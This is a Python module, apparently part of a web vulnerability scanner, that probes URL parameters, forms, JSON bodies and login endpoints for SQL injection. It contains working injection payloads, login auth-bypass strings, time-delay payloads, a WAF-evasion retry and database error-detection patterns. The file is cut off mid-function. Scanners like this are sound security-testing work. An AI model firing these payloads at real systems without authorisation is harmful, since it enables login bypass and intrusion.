"""

SQL Injection Scanner Module for Nyxel.

Tests URL parameters and form fields for SQL injection vulnerabilities
using three detection techniques:
  1. Error-based: Looks for database error patterns in responses
  2. Boolean-based: Compares responses for always-true vs always-false conditions
  3. Time-based: Measures response time delta with SLEEP/WAITFOR injections

This module does NOT modify or delete data — it uses safe, read-only probes.
"""

import sys
import os
import re
import time
import uuid
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


# SQL error patterns by database engine
SQL_ERROR_PATTERNS = {
    "MySQL": [
        r"you have an error in your sql syntax",
        r"warning.*?\bmysql",
        r"unclosed quotation mark",
        r"mysql_fetch",
        r"mysqli_",
        r"com\.mysql\.jdbc",
        r"mysql server version for the right syntax",
        r"check the manual that corresponds to your (mysql|mariadb) server",
        r"\bmariadb\b.*?(error|syntax)",
    ],
    "PostgreSQL": [
        r"pg_query\(\)",
        r"pg_exec\(\)",
        r"valid PostgreSQL result",
        r"unterminated quoted string",
        r"syntax error at or near",
        r"org\.postgresql\.util\.psqlexception",
        r"pg::syntaxerror",
    ],
    "MSSQL": [
        r"microsoft.*?odbc.*?sql.*?server",
        r"\bsqlserver\b",
        r"unclosed quotation mark after the character string",
        r"microsoft ole db provider for sql server",
        r"mssql_query\(\)",
        r"system\.data\.sqlclient\.sqlexception",
        r"incorrect syntax near",
        r"microsoft jet database engine",
    ],
    "SQLite": [
        r"sqlite3\.OperationalError",
        r"unrecognized token",
        r"near \".*?\": syntax error",
        r"SQLITE_ERROR",
        r"sqlite\.exception",
    ],
    # Found via a real OWASP Benchmark run: HSQLDB's own error text was
    # entirely absent from this table, so a genuinely exposed, verbose
    # SQL error (org.hsqldb.HsqlException / SQLSyntaxErrorException,
    # fully visible in the response) went completely undetected despite
    # being as clear-cut as any named-vendor pattern already covered here.
    "HSQLDB": [
        r"org\.hsqldb\.",
        r"hsqlexception",
        r"malformed string",
        r"unexpected token.*?required",
    ],
    "Oracle": [
        r"ora-\d{5}",
        r"oracle.*?driver",
        r"quoted string not properly terminated",
        r"oracle\.jdbc",
        r"sql command not properly ended",
    ],
    "DB2": [
        r"db2 sql error",
        r"sqlcode[=:]\s*-\d+",
        r"com\.ibm\.db2\.jcc",
    ],
    "Sybase/SAP ASE": [
        r"sybase.*?server message",
        r"sybase.*?dynamic sql error",
        r"com\.sybase\.jdbc",
    ],
    "Informix": [
        r"com\.informix\.jdbc",
        r"informix odbc driver",
        r"exception in module.*?informix",
    ],
    "Firebird/Interbase": [
        r"dynamic sql error",
        r"firebird.*?error",
        r"unsuccessful metadata update",
    ],
    "ORM/Framework": [
        r"django\.db\.utils\.(operationalerror|programmingerror|integrityerror)",
        r"sqlalchemy\.exc\.(operationalerror|programmingerror|integrityerror)",
        r"org\.hibernate\.exception\.(sql|constraintviolation)exception",
        r"active_?record::statementinvalid",
        r"pdoexception",
        r"illuminate\\database\\queryexception",
        # Spring JDBC's own exception wrapper -- vendor-agnostic (wraps
        # whatever JDBC driver is underneath: HSQLDB, MySQL, Postgres...),
        # so this catches a Spring-backed app's real SQL error regardless
        # of which specific database table above does or doesn't have
        # that vendor's own pattern yet.
        r"org\.springframework\.jdbc\.(badsqlgrammarexception|uncategorizedsqlexception)",
        r"java\.sql\.sqlsyntaxerrorexception",
    ],
    "Generic": [
        r"sql syntax.*?error",
        r"syntax error.*?sql",
        r"unexpected end of sql",
        r"invalid.*?query",
        r"database error",
        r"warning.*?on line \d+.*?sql",
        r"unclosed quotation mark",
        r"quoted string not properly terminated",
    ]
}

# Error-based injection payloads.
#
# Covers the three breakout CONTEXTS a parameter's value is commonly used in
# server-side, not just the bare-single-quote case:
#   - quoted string:   ... WHERE x = 'INPUT'           -> break with  '
#   - parenthesised:   ... WHERE x IN ('INPUT')  /  LIKE ('%INPUT%')
#                      (the shape OWASP Juice Shop's /rest/products/search uses)
#                      -> needs  ')  or  '))  to break out; a lone ' just
#                      errors-free or returns clean, so the paren variants are
#                      not optional — without them that whole class is missed.
#   - numeric/unquoted: ... WHERE id = INPUT           -> break with bare OR/AND
#
# Comments use "-- -" (dash-space-dash): MySQL requires whitespace after "--"
# for it to start a comment at all, and the trailing "-" gives that comment a
# body so a stray following char can't un-comment it.
#
# Deliberately NO stacked/destructive payloads (e.g. "'; DROP TABLE ..."):
# this module's contract is read-only probes, and a driver that allows stacked
# queries would actually execute a DROP against a live target. Error-based
# detection never needs to modify data — a malformed quote/paren is enough to
# surface a DB error.
ERROR_PAYLOADS = [
    "'",
    "\"",
    "')",
    "\")",
    "'))",
    "\"))",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "') OR ('1'='1",
    "')) OR (('1'='1",
    "' OR '1'='1' -- -",
    "') OR ('1'='1' -- -",
    " OR 1=1-- -",
    "1' ORDER BY 1-- -",
    "1') ORDER BY 1-- -",
    "1' UNION SELECT NULL-- -",
    "1') UNION SELECT NULL-- -",
    "1)) UNION SELECT NULL-- -",
    "1 AND 1=CONVERT(int,(SELECT @@version))-- -",
]

# Boolean-based injection pairs (true_payload, false_payload).
#
# AND-based pairs (primary): appended to a value that ALREADY matches a real
# row (the overwhelmingly common real-world case — a tester targets a valid
# ID/username), "id='1' AND '1'='1'" reproduces the baseline exactly while
# "id='1' AND '1'='2'" forces zero rows. This is what makes the true-response
# genuinely equal baseline and the false-response genuinely diverge.
#
# OR-based pairs (secondary): kept for the opposite case — an ALREADY-FALSE
# baseline (e.g. probing a nonexistent ID, or a search box with no natural
# match). There, OR widens the true-condition result set from empty to
# everything, which is itself a strong signal. OR is deliberately NOT used
# as the primary pair: "id='1' OR '1'='2'" still evaluates true purely from
# the first clause whenever the baseline value is already valid, so its
# "false" side isn't actually false — that produced real false negatives
# against DVWA's own blind SQLi page during validation.
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
    (" AND 1=1", " AND 1=2"),
    # Parenthesised context (value used inside IN(...)/LIKE(...)/a function
    # call) — the AND-based pair above can't break out of a closing paren, so
    # a blind-SQLi point that only exists in that context was invisible.
    ("') AND ('1'='1", "') AND ('1'='2"),
    ("')) AND (('1'='1", "')) AND (('1'='2"),
    ("' OR '1'='1' -- -", "' OR '1'='2' -- -"),
    ("\" OR \"1\"=\"1\" -- -", "\" OR \"1\"=\"2\" -- -"),
    ("') OR ('1'='1' -- -", "') OR ('1'='2' -- -"),
    (" OR 1=1 -- -", " OR 1=2 -- -"),
]

# Time-based payloads as templates: {n} is the sleep length in seconds, so the
# same shape can be fired with 0s (control), a short delay, and a long delay to
# prove the delay actually TRACKS the injected sleep rather than being network
# jitter, a uniformly slow site, or a hung/blocked request.
TIME_PAYLOAD_TEMPLATES = [
    ("MySQL", "' OR SLEEP({n}) -- "),
    ("MySQL", "\" OR SLEEP({n}) -- "),
    # Parenthesised-context variants (value inside IN(...)/LIKE(...)/func()):
    # a lone "' OR SLEEP" can't break out of a trailing ")", so these cover the
    # same context the error/boolean paren payloads above do.
    ("MySQL", "') OR SLEEP({n})-- -"),
    ("MySQL", "')) OR SLEEP({n})-- -"),
    (" (numeric) ", " OR SLEEP({n})-- -"),
    ("MSSQL", "'; WAITFOR DELAY '0:0:{n}' -- "),
    ("MSSQL", "') WAITFOR DELAY '0:0:{n}'-- -"),
    ("PostgreSQL", "'; SELECT pg_sleep({n}) -- "),
    ("PostgreSQL", "') OR pg_sleep({n})-- -"),
]
# Control stays fast; short and long must be separated by (LONG-SHORT) seconds.
TIME_CONTROL_N = 0
TIME_SHORT_N = 3
TIME_LONG_N = 6


# ── JSON auth-bypass SQLi (SPA login endpoints) ──────────────────────────────
# The headline SPA/API SQLi — a login endpoint that takes a JSON body and
# concatenates the identifier straight into its auth query — produces NO SQL
# error and NO response-length tell: it just SUCCEEDS, returning a token/
# session the benign request didn't get. None of the error/boolean/time checks
# above can see that (they look for errors or content diffs, not an auth-state
# transition), and the endpoint has no URL/form parameter for them to target in
# the first place — it's a JSON body discovered from a JS bundle. This check
# exists specifically for that class (e.g. OWASP Juice Shop's POST
# /rest/user/login with {"email":"' OR 1=1--"}).
LOGIN_PATH_HINTS = ("login", "signin", "sign-in", "authenticate", "/auth",
                    "session", "/token", "logon")
# Common JSON credential field-name shapes, tried in order. We don't know the
# real schema for a JS-discovered endpoint, so a small, high-likelihood set is
# tried rather than blind-guessing every field name.
CRED_FIELD_SHAPES = [
    ("email", "password"),
    ("username", "password"),
    ("user", "password"),
    ("email", "pass"),
    ("login", "password"),
    ("identifier", "password"),
]
# Classic auth-bypass payloads placed in the identifier field. Read-only: they
# change the WHERE clause's truth, they don't modify data.
AUTH_BYPASS_PAYLOADS = [
    "' OR 1=1-- -",
    "' OR '1'='1",
    "') OR ('1'='1'-- -",
    "' OR 1=1#",
    "admin'-- -",
]
# Body indicators that a response represents an AUTHENTICATED session — a
# token, a JWT, or an explicit success flag. Matched case-insensitively.
# (Session cookies are checked separately, via the Set-Cookie header.)
AUTH_SUCCESS_INDICATORS = ("token", "jwt", "\"authentication\"", "access_token",
                           "id_token", "\"bearer\"", "\"success\":true",
                           "\"authenticated\":true")
# Set-Cookie names that look like a granted session (vs a CSRF/analytics cookie).
SESSION_COOKIE_HINTS = ("session", "sess", "auth", "token", "sid", "jwt", "connect.sid")


class SQLiScannerModule(BaseModule):
    """
    Module: SQL Injection Scanner.
    Tests for error-based, boolean-based, and time-based SQL injection.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("sqli_timeout", 10)
        self.time_threshold = self.config.get("sqli_time_threshold", 2.5)
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "SQL Injection Scanner"

    def _detect_sql_error(self, response_text):
        """Check if response contains SQL error patterns.

        Case-insensitive against the RAW response. Several entries in
        SQL_ERROR_PATTERNS carry real uppercase (SQLITE_ERROR, ORA-NNNNN,
        VIEWSTATE-style tokens, ...). The old code lowercased the response but
        left the patterns uppercase and did a case-sensitive match, so those
        patterns could NEVER fire — a verbatim, clearly-exposed DB error went
        undetected. Confirmed against OWASP Juice Shop: its /rest/products/
        search?q= returns a literal "SQLITE_ERROR: SELECTs to the left and
        right of UNION do not have the same number of result columns" on a
        UNION-based payload, which this silently missed until now.
        """
        for db_type, patterns in SQL_ERROR_PATTERNS.items():
            for pattern in patterns:
                if re.search(pattern, response_text, re.IGNORECASE):
                    return db_type
        return None

    def _get_baseline_response(self, url):
        """Get a baseline response for comparison."""
        try:
            resp = self.session.get(url, timeout=self.req_timeout, verify=False)
            return resp.text, resp.status_code, len(resp.text)
        except requests.RequestException:
            return "", 0, 0

    def _test_json_body_injection(self, url, method, example_body, string_fields):
        """
        Schema-aware injection against a JSON-RPC-style POST/PUT/PATCH body.

        Every other test in this module targets URL query parameters or
        x-www-form-urlencoded form fields -- neither exists on a modern
        JSON API endpoint (this app's own /api/*/v1/* RPC surface takes a
        typed JSON object, discovered via its OpenAPI requestBody schema/
        example rather than guessed). Without this, every such endpoint was
        entirely invisible to SQLi testing regardless of how many were
        discovered, no matter how thorough the URL-parameter tests were.

        example_body is a REAL, schema-valid example object (from the
        OpenAPI spec's requestBody.content.application/json.example) --
        using it as the base means every field the target expects is
        already present with a plausible value, so injecting into one
        field at a time doesn't get the whole request rejected as
        malformed before the payload ever reaches the handler.
        string_fields restricts injection to fields the schema itself
        declares as type:string -- mutating a number/boolean/array field
        into a string would just fail validation, not test anything.
        """
        findings = []
        try:
            baseline_resp = self.session.request(method, url, json=example_body, timeout=self.req_timeout, verify=False)
            baseline_text = baseline_resp.text
        except requests.RequestException:
            baseline_text = ""
        baseline_db_type = self._detect_sql_error(baseline_text) if baseline_text else None

        for field in string_fields:
            original_value = example_body.get(field, "")
            if not isinstance(original_value, str):
                continue
            for payload in ERROR_PAYLOADS:
                test_body = dict(example_body)
                test_body[field] = original_value + payload
                try:
                    resp = self.session.request(method, url, json=test_body, timeout=self.req_timeout, verify=False)
                except requests.RequestException:
                    continue
                db_type = self._detect_sql_error(resp.text)
                if db_type and db_type == baseline_db_type:
                    continue
                if db_type:
                    finding = {
                        "type": "error_based_json_body", "field": field,
                        "payload": payload, "db_engine": db_type,
                        "url": url, "method": method,
                    }
                    findings.append(finding)
                    req_data = {
                        "url": url, "method": method,
                        "headers": {"Content-Type": "application/json"},
                        "data": test_body,
                    }
                    self.log_poc_event(
                        "SQL_Injection", req_data,
                        f"Error-based SQLi in JSON body field '{field}' ({method} {url}) — {db_type} error detected",
                        severity="Critical"
                    )
                    break
        return findings

    def _looks_like_login_endpoint(self, url):
        return any(hint in urlparse(url).path.lower() for hint in LOGIN_PATH_HINTS)

    @staticmethod
    def _looks_authenticated(status, text, set_cookie):
        """A response that granted a session: an auth token/flag in the body,
        or a session-looking Set-Cookie. Deliberately a low bar — the
        auth-bypass check relies on a TRANSITION (benign refused, payload
        granted), so a broad 'looks authenticated' that also matches the
        benign response just means no transition and no finding, never a
        false positive."""
        t = (text or "").lower()
        if any(ind in t for ind in AUTH_SUCCESS_INDICATORS):
            return True
        sc = (set_cookie or "").lower()
        if sc:
            cookie_name = sc.split("=", 1)[0]
            if any(k in cookie_name for k in SESSION_COOKIE_HINTS):
                return True
        return False

    def _auth_post(self, url, body):
        """
        Fresh, cookie-less JSON POST. Each benign/bypass/confirm request in the
        auth-bypass check MUST be independent: a successful bypass that sets a
        session cookie must not carry over and make the next benign request
        look authenticated. Also ignores the crawl's configured
        --session-cookie on purpose — the whole question is whether valid
        credentials are required, which an already-authenticated session would
        mask. Returns (status, text, set_cookie) or None on a network error.
        """
        s = requests.Session()
        ua = self.session.headers.get("User-Agent", "")
        if ua:
            s.headers["User-Agent"] = ua
        api_key = self.config.get("api_key", "")
        if api_key:
            s.headers[self.config.get("api_key_header", "X-WorldMonitor-Key")] = api_key
        try:
            resp = s.post(url, json=body, timeout=self.req_timeout, verify=False)
            return resp.status_code, (resp.text or ""), (resp.headers.get("Set-Cookie") or "")
        except requests.RequestException:
            return None
        finally:
            s.close()

    def _test_json_auth_bypass(self, url):
        """
        SQLi authentication bypass on a JSON login endpoint, detected by an
        auth-state TRANSITION rather than an error signature or a content diff
        (the error/boolean/time checks can't see this class: a bypass produces
        no DB error and no length tell — the request just succeeds).

        For each common credential field-shape: send a benign request with a
        random, definitely-wrong password; it must be REFUSED. Then send the
        same request with a classic SQLi auth-bypass payload in the identifier
        field; if it is now GRANTED a session the benign request never got,
        that is the bypass. A random wrong password means any success is the
        injection's doing, not valid creds; re-confirming the benign refusal
        on a fresh session rules out a flaky backend or an account coming
        alive mid-scan. This is the OWASP Juice Shop POST /rest/user/login
        {"email":"' OR 1=1--"} class.
        """
        findings = []
        if not self._looks_like_login_endpoint(url):
            return findings

        wrong_pw = "Nyxel!" + uuid.uuid4().hex[:12]  # not any real account's password

        for id_field, pw_field in CRED_FIELD_SHAPES:
            benign_id = "nyxel_probe_" + uuid.uuid4().hex[:8] + "@example.invalid"
            benign_body = {id_field: benign_id, pw_field: wrong_pw}

            benign = self._auth_post(url, benign_body)
            if benign is None:
                continue
            b_status, b_text, b_cookie = benign
            # This field-shape isn't the one the endpoint expects (wrong field
            # names / wrong method) — don't read a 404/405 as anything.
            if b_status in (404, 405):
                continue
            # Benign wrong creds already look authenticated => this endpoint
            # isn't gating on credentials at all; not a SQLi-bypass signal.
            if self._looks_authenticated(b_status, b_text, b_cookie):
                continue

            for payload in AUTH_BYPASS_PAYLOADS:
                bypass_body = {id_field: payload, pw_field: wrong_pw}
                bypass = self._auth_post(url, bypass_body)
                if bypass is None:
                    continue
                p_status, p_text, p_cookie = bypass
                if not (p_status == 200 and self._looks_authenticated(p_status, p_text, p_cookie)):
                    continue

                # Confirm the benign request is STILL refused (fresh session),
                # so a transient backend state can't masquerade as a bypass.
                confirm = self._auth_post(url, benign_body)
                if confirm is not None:
                    c_status, c_text, c_cookie = confirm
                    if self._looks_authenticated(c_status, c_text, c_cookie):
                        continue  # benign now succeeds too — not credential-gated

                findings.append({
                    "type": "json_auth_bypass",
                    "identifier_field": id_field,
                    "payload": payload,
                    "url": url,
                    "method": "POST",
                })
                req_data = {
                    "url": url, "method": "POST",
                    "headers": {"Content-Type": "application/json"},
                    "data": bypass_body,
                }
                self.log_poc_event(
                    "SQL_Injection", req_data,
                    f"SQLi authentication bypass at POST {url} — a benign credential request "
                    f"(random wrong password) was refused, but injecting {payload!r} into the "
                    f"'{id_field}' field returned an authenticated session the benign request "
                    f"never got",
                    severity="Critical",
                )
                return findings  # one confirmed bypass is definitive
        return findings

    def _test_error_based(self, base_url, params, baseline_text=""):
        """
        Test for error-based SQL injection.

        Checked against the page's own unmodified baseline response first:
        several "Generic" patterns here (r"database error", r"invalid.*?query")
        are broad enough to legitimately appear in an app's ordinary copy
        (a help page, a generic validation message) with nothing to do with
        SQL. Without ruling out "this text was already on the page before
        we sent any payload," the very first payload against such a page
        would misfire as a Critical SQLi finding on every parameter.
        """
        findings = []
        baseline_db_type = self._detect_sql_error(baseline_text) if baseline_text else None
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            for payload in ERROR_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = [original_value + payload]
                
                # Reconstruct URL with injected param
                parsed = urlparse(base_url)
                query_string = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=query_string))
                
                try:
                    resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    if resp.status_code in (403, 406):
                        # WAF block detected: retry with double URL encoding
                        bypass_payload = self.apply_waf_bypass(payload, "double_url")
                        test_params[param_name] = [original_value + bypass_payload]
                        query_string = urlencode(test_params, doseq=True)
                        test_url = urlunparse(parsed._replace(query=query_string))
                        resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    db_type = self._detect_sql_error(resp.text)
                    if db_type and db_type == baseline_db_type:
                        # This exact error pattern was already present before
                        # we injected anything -- not evidence of anything we
                        # caused.
                        continue
                    if db_type:
                        finding = {
                            "type": "error_based",
                            "parameter": param_name,
                            "payload": payload,
                            "db_engine": db_type,
                            "url": test_url,
                        }
                        findings.append(finding)
                        
                        req_data = {
                            "url": test_url,
                            "method": "GET",
                            "headers": dict(self.session.headers),
                        }
                        self.log_poc_event(
                            "SQL_Injection", req_data,
                            f"Error-based SQLi in param '{param_name}' — {db_type} error detected",
                            severity="Critical"
                        )
                        break  # One finding per param is enough
                except requests.RequestException:
                    continue
        return findings

    def _test_boolean_based(self, base_url, params, baseline_text="", baseline_len=0):
        """
        Test for boolean-based blind SQL injection.

        Anchored to a baseline (the page's normal, un-injected response)
        rather than just comparing true-vs-false to each other: a page with
        any per-request dynamic content (CSRF token, timestamp, ad slot)
        will show a true/false length difference for reasons that have
        nothing to do with SQL logic. Requiring the TRUE condition to look
        like baseline (data still returned) while the FALSE condition
        diverges sharply from BOTH is a much stronger signal that the
        injected boolean is actually being evaluated by the query.
        """
        findings = []
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""

            for true_payload, false_payload in BOOLEAN_PAIRS:
                # Request with always-true condition
                true_params = params.copy()
                true_params[param_name] = [original_value + true_payload]
                parsed = urlparse(base_url)
                true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))

                # Request with always-false condition
                false_params = params.copy()
                false_params[param_name] = [original_value + false_payload]
                false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))

                try:
                    true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                    false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    if true_resp.status_code in (403, 406) or false_resp.status_code in (403, 406):
                        bypass_true = self.apply_waf_bypass(original_value + true_payload, "double_url")
                        bypass_false = self.apply_waf_bypass(original_value + false_payload, "double_url")
                        true_params[param_name] = [bypass_true]
                        false_params[param_name] = [bypass_false]
                        true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))
                        false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))
                        true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                        false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    true_len = len(true_resp.text)
                    false_len = len(false_resp.text)
                    true_vs_false_diff = abs(true_len - false_len)

                    if true_resp.status_code != 200:
                        continue

                    # Strong signal: TRUE tracks baseline closely, FALSE diverges
                    # from both. Thresholds are deliberately tight (a few bytes,
                    # not the old flat 50) — many real apps (DVWA's blind SQLi
                    # included) render a terse one-line status message where the
                    # true/false difference is a handful of bytes ("exists" vs
                    # "MISSING"), and a coarse threshold missed exactly that.
                    # The tight threshold's false-positive risk is covered by
                    # requiring TRUE to almost exactly match baseline (ruling out
                    # generic per-request noise) and by the confirmation re-check
                    # below (ruling out one-off noise on the FALSE request).
                    if baseline_len > 0:
                        true_vs_baseline = abs(true_len - baseline_len)
                        false_vs_baseline = abs(false_len - baseline_len)
                        is_boolean_sqli = (
                            true_vs_false_diff >= 3
                            and true_vs_baseline <= max(5, baseline_len * 0.005)
                            and false_vs_baseline >= max(3, baseline_len * 0.001)
                        )
                    else:
                        # No baseline available (e.g. request failed) — fall back
                        # to the weaker true-vs-false-only comparison.
                        is_boolean_sqli = true_vs_false_diff > 50

                    if is_boolean_sqli:
                        # Confirm: re-fetch the FALSE condition once more and
                        # require it to still diverge from baseline the same
                        # way — rules out a one-off fluctuation (ad slot,
                        # timestamp, request counter) being mistaken for a
                        # real conditional response.
                        try:
                            confirm_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)
                            confirm_diverges = abs(len(confirm_resp.text) - baseline_len) >= max(3, baseline_len * 0.001)
                        except requests.RequestException:
                            confirm_diverges = False
                        if baseline_len > 0 and not confirm_diverges:
                            continue
                        finding = {
                            "type": "boolean_based",
                            "parameter": param_name,
                            "true_payload": true_payload,
                            "false_payload": false_payload,
                            "response_length_diff": true_vs_false_diff,
                        }
                        findings.append(finding)

                        req_data = {
                            "url": true_url,
                            "method": "GET",
                            "headers": dict(self.session.headers),
                        }
                        self.log_poc_event(
                            "SQL_Injection_Boolean", req_data,
                            f"Boolean-based SQLi in param '{param_name}' — {true_vs_false_diff}B response diff",
                            severity="High"
                        )
                        break
                except requests.RequestException:
                    continue
        return findings

    def _timed_get(self, url, timeout):
        """Issue a GET and return (response_or_None, elapsed_seconds)."""
        start = time.time()
        try:
            resp = self.session.get(url, timeout=timeout, verify=False)
            return resp, time.time() - start
        except requests.RequestException:
            return None, time.time() - start

    def _url_with(self, base_url, params, param_name, value):
        test_params = params.copy()
        test_params[param_name] = [value]
        parsed = urlparse(base_url)
        return urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

    def _test_time_based(self, base_url, params, baseline_elapsed=0.5):
        """
        Test for time-based blind SQL injection with a DIFFERENTIAL proof.

        A single slow response proves nothing: the site may be slow or
        overloaded, the request may have timed out or been blocked (a failed
        request can look like a long "delay"), or it may be plain network
        jitter. To report a finding we require the response time to actually
        TRACK the injected sleep length:

          * control (SLEEP 0) must come back fast,
          * short  (SLEEP 3) must be ~3s slower than control,
          * long   (SLEEP 6) must be ~3s slower again than short.

        Only an injected sleep executing server-side produces that staircase.
        Requests that fail outright (connection error / timeout -> resp is
        None) are discarded, never counted as a delay.
        """
        findings = []
        req_timeout = self.req_timeout + TIME_LONG_N + 2
        # Tolerance: real server-side sleeps overshoot slightly; we allow the
        # measured gap to fall up to this many seconds short of the ideal.
        slack = 1.2

        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""

            for db_type, template in TIME_PAYLOAD_TEMPLATES:
                control = original_value + template.format(n=TIME_CONTROL_N)
                short = original_value + template.format(n=TIME_SHORT_N)
                long_ = original_value + template.format(n=TIME_LONG_N)

                c_resp, c_elapsed = self._timed_get(self._url_with(base_url, params, param_name, control), req_timeout)
                if c_resp is None:
                    continue  # can't reach it with this payload shape — not a timing signal
                # A fast-but-blocked response (403/406) means the payload never
                # reached the query; skip rather than read its speed as "safe".
                if c_resp.status_code in (403, 406):
                    continue

                s_resp, s_elapsed = self._timed_get(self._url_with(base_url, params, param_name, short), req_timeout)
                if s_resp is None:
                    continue
                # Short must be ~TIME_SHORT_N slower than the no-sleep control.
                if (s_elapsed - c_elapsed) < (TIME_SHORT_N - slack):
                    continue

                l_resp, l_elapsed = self._timed_get(self._url_with(base_url, params, param_name, long_), req_timeout)
                if l_resp is None:
                    continue
                # Long must be ~TIME_LONG_N slower than control AND the
                # short->long step must track the extra sleep. This is what a
                # uniformly slow site or a one-off spike cannot fake.
                step = (TIME_LONG_N - TIME_SHORT_N)
                if (l_elapsed - c_elapsed) < (TIME_LONG_N - slack):
                    continue
                if (l_elapsed - s_elapsed) < (step - slack):
                    continue

                detail = (
                    f"Time-based SQLi in param '{param_name}' ({db_type}): "
                    f"delay tracks the injected sleep — control(0s)={round(c_elapsed, 2)}s, "
                    f"SLEEP({TIME_SHORT_N})={round(s_elapsed, 2)}s, SLEEP({TIME_LONG_N})={round(l_elapsed, 2)}s."
                )
                finding = {
                    "type": "time_based",
                    "parameter": param_name,
                    "payload": short,
                    "db_engine": db_type,
                    "control_time_seconds": round(c_elapsed, 2),
                    "short_time_seconds": round(s_elapsed, 2),
                    "long_time_seconds": round(l_elapsed, 2),
                }
                findings.append(finding)

                req_data = {
                    "url": self._url_with(base_url, params, param_name, short),
                    "method": "GET",
                    "headers": dict(self.session.headers),
                    "differential": {
                        "control_0s": round(c_elapsed, 2),
                        f"sleep_{TIME_SHORT_N}s": round(s_elapsed, 2),
                        f"sleep_{TIME_LONG_N}s": round(l_elapsed, 2),
                    },
                }
                self.log_poc_event(
                    "SQL_Injection_Time", req_data, detail, severity="High"
                )
                break
        return findings

    def _test_boolean_based_forms(self, url):
        """
        Boolean-based blind SQLi against POST/GET form fields — the form
        counterpart to _test_boolean_based (which only covers URL query
        parameters). Without this, a form whose backend escapes quotes but
        not unquoted logic (e.g. DVWA Medium: `mysqli_real_escape_string()`
        on an id used unquoted in the query, so `' OR '1'='1` is neutered
        but ` AND 1=1` / ` AND 1=2` still change the query's logic) was
        invisible to _test_post_forms, which only ever tries quote-based
        ERROR_PAYLOADS and only ever looks for a raw DB error message —
        never a response-content difference. That combination silently
        missed exactly the class of filter DVWA Medium (and plenty of
        real apps with partial input sanitization) demonstrates.
        """
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action = form["action"]
            method = form["method"]
            base_data = form["base_data"]

            try:
                if method == "POST":
                    baseline_resp = self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    baseline_resp = self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_len = len(baseline_resp.text)
            except requests.RequestException:
                continue
            if baseline_len == 0:
                continue

            for field in form["testable_fields"]:
                original_value = base_data.get(field, "")
                for true_payload, false_payload in BOOLEAN_PAIRS:
                    true_data = base_data.copy()
                    true_data[field] = original_value + true_payload
                    false_data = base_data.copy()
                    false_data[field] = original_value + false_payload

                    try:
                        if method == "POST":
                            true_resp = self.session.post(action, data=true_data, timeout=self.req_timeout, verify=False)
                            false_resp = self.session.post(action, data=false_data, timeout=self.req_timeout, verify=False)
                        else:
                            true_resp = self.session.get(action, params=true_data, timeout=self.req_timeout, verify=False)
                            false_resp = self.session.get(action, params=false_data, timeout=self.req_timeout, verify=False)
                    except requests.RequestException:
                        continue

                    if true_resp.status_code != 200:
                        continue

                    true_len = len(true_resp.text)
                    false_len = len(false_resp.text)
                    true_vs_false_diff = abs(true_len - false_len)
                    true_vs_baseline = abs(true_len - baseline_len)
                    false_vs_baseline = abs(false_len - baseline_len)

                    # Same anchored-to-baseline logic as _test_boolean_based:
                    # TRUE must look like baseline (data still returned),
                    # FALSE must diverge from both — see that method's
                    # docstring for why this beats a bare true-vs-false diff.
                    is_boolean_sqli = (
                        true_vs_false_diff >= 3
                        and true_vs_baseline <= max(5, baseline_len * 0.005)
                        and false_vs_baseline >= max(3, baseline_len * 0.001)
                    )
                    if not is_boolean_sqli:
                        continue

                    try:
                        if method == "POST":
                            confirm_resp = self.session.post(action, data=false_data, timeout=self.req_timeout, verify=False)
                        else:
                            confirm_resp = self.session.get(action, params=false_data, timeout=self.req_timeout, verify=False)
                        confirm_diverges = abs(len(confirm_resp.text) - baseline_len) >= max(3, baseline_len * 0.001)
                    except requests.RequestException:
                        confirm_diverges = False
                    if not confirm_diverges:
                        continue

                    finding = {
                        "type": "boolean_based_form",
                        "field": field,
                        "true_payload": true_payload,
                        "false_payload": false_payload,
                        "response_length_diff": true_vs_false_diff,
                        "url": action,
                        "method": method,
                    }
                    findings.append(finding)

                    req_data = {
                        "url": action,
                        "method": method,
                        "headers": {"Content-Type": "application/x-www-form-urlencoded"} if method == "POST" else {},
                        "data": true_data,
                    }
                    self.log_poc_event(
                        "SQL_Injection_Boolean", req_data,
                        f"Boolean-based SQLi in {method} form field '{field}' at {action} — "
                        f"{true_vs_false_diff}B response diff",
                        severity="High"
                    )
                    break
        return findings

    def _test_post_forms(self, url):
        """
        Test every <form> discovered on `url` for SQLi, submitting to the
        form's ACTUAL action/method rather than assuming it posts back to
        the same page it was found on (most login/search forms don't).
        """
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action = form["action"]
            method = form["method"]
            base_data = form["base_data"]

            try:
                if method == "POST":
                    baseline_resp = self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    baseline_resp = self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_db_type = self._detect_sql_error(baseline_resp.text)
            except requests.RequestException:
                baseline_db_type = None

